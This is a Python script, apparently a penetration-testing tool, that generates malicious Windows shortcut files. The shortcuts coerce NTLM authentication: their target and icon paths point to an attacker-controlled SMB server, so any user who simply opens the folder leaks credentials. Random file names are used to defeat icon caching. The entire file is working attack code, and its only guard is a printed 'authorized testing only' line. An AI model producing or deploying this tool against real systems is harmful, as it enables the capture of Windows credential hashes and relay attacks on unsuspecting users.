#!/usr/bin/env python3
"""
lnky.py - Create Windows shortcut (.lnk) files that coerce NTLM authentication

Cross-platform tool for generating malicious LNK files. When a user merely browses
the folder containing the shortcut, Windows attempts to resolve the icon/path,
triggering an NTLM authentication request to the attacker-controlled SMB server.
"""

import argparse
import random
import os
import sys

try:
    from pylnk3 import Lnk
except ImportError:
    print("\033[91m[-] pylnk3 not installed. Run: pip install pylnk3\033[0m")
    sys.exit(1)


# Color codes
CYAN = "\033[96m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
RED = "\033[91m"
MAGENTA = "\033[95m"
GRAY = "\033[90m"
RESET = "\033[0m"


def create_lnk(lhost, name, output_dir="."):
    """
    Create a malicious LNK file that points to a remote SMB share.
    
    Args:
        lhost: Attacker SMB server IP address
        name: Output LNK filename
        output_dir: Directory to save the LNK file
    """
    # Ensure .lnk extension
    if not name.endswith(".lnk"):
        name += ".lnk"
    
    filepath = os.path.join(output_dir, name)
    
    # Generate random paths to avoid Windows icon caching
    random_id = random.randint(1000, 9999)
    target_path = f"\\\\{lhost}\\x\\file_{random_id}.png"
    icon_path = f"\\\\{lhost}\\x\\icon_{random_id}.ico"
    
    print(f"{CYAN}[*] Creating LNK file: {filepath}{RESET}")
    print(f"{GRAY}[*] Target path: {target_path}{RESET}")
    
    # Validate output directory exists
    if not os.path.isdir(output_dir):
        print(f"{RED}[-] Output directory does not exist: {output_dir}{RESET}")
        sys.exit(1)
    
    # Check if file already exists
    if os.path.exists(filepath):
        print(f"{YELLOW}[!] File already exists, overwriting: {filepath}{RESET}")
    
    try:
        # Create LNK using pylnk3
        lnk = Lnk()
        
        # Set target to UNC path (forces authentication)
        lnk.target = target_path
        
        # Set icon location (also forces authentication when rendered)
        lnk.icon = icon_path
        
        # Set window style (1 = normal window)
        lnk.window_style = 1
        
        # Set description
        lnk.description = "Browsing to the dir this file lives in will perform an authentication request."
        
        # Save the LNK file
        lnk.save(filepath)
        
        print(f"{GREEN}[+] Successfully created: {filepath}{RESET}")
        print(f"{MAGENTA}[!] For authorized security testing only{RESET}")
        
        return filepath
        
    except Exception as e:
        print(f"{RED}[-] Error creating LNK: {e}{RESET}")
        sys.exit(1)


def main():
    parser = argparse.ArgumentParser(
        description="Create malicious LNK files that coerce NTLM authentication",
        epilog="Example: python lnky.py -lhost 10.0.3.99 -name document"
    )
    
    parser.add_argument(
        "-lhost", "--lhost",
        required=True,
        help="Attacker SMB server IP address"
    )
    
    parser.add_argument(
        "-name", "--name",
        required=True,
        help="Output LNK filename (.lnk added if missing)"
    )
    
    parser.add_argument(
        "-o", "--output",
        default=".",
        help="Output directory (default: current directory)"
    )
    
    args = parser.parse_args()
    
    # Validate IP format (basic check)
    parts = args.lhost.split(".")
    if len(parts) != 4 or not all(p.isdigit() and 0 <= int(p) <= 255 for p in parts):
        print(f"{RED}[-] Invalid IP address format{RESET}")
        sys.exit(1)
    
    create_lnk(args.lhost, args.name, args.output)


if __name__ == "__main__":
    main()